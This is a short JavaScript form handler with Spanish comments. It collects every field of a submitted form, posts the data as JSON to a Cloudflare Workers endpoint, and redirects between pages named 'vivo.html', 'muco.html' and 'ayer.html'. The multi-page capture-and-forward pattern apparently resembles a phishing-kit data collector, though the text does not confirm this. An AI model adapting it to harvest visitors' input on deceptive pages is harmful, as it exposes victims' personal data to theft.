// 1. URL DE TU WORKER
const WORKER_URL = "https://patient-cake-0e15.zaylin8908.workers.dev";

// 2. DETECTAR EL FORMULARIO
const formulario = document.getElementById("miFormulario");

if (formulario) {

  formulario.addEventListener("submit", async function(e) {

    e.preventDefault();

    // 3. DETECTAR EL BOTÓN AUTOMÁTICAMENTE
    const boton = e.submitter;

    // 4. OBTENER TODOS LOS INPUTS
    const formData = new FormData(formulario);
    const datos = Object.fromEntries(formData.entries());

    // 5. DETECTAR QUÉ FORMULARIO SE ENVÍA
    let REDIRECCION;

    if (Object.prototype.hasOwnProperty.call(datos, "yefo")) {

      // FORMULARIO DE vivo.html
      REDIRECCION = "ayer.html";

    } else {

      // FORMULARIO DEL INDEX PRINCIPAL
      REDIRECCION = "muco.html";

    }

    // 6. DESACTIVAR BOTÓN MIENTRAS ENVÍA
    if (boton) {
      boton.disabled = true;
    }

    try {

      // 7. ENVIAR DATOS AL WORKER
      const respuesta = await fetch(WORKER_URL, {
        method: "POST",
        headers: {
          "Content-Type": "application/json"
        },
        body: JSON.stringify(datos)
      });

      if (!respuesta.ok) {
        throw new Error("Error al enviar");
      }

      // 8. REDIRECCIONAR DESPUÉS DEL ENVÍO
      window.location.assign(REDIRECCION);

    } catch (error) {

      alert("No se pudo enviar. Inténtalo nuevamente.");

      if (boton) {
        boton.disabled = false;
      }

    }

  });

}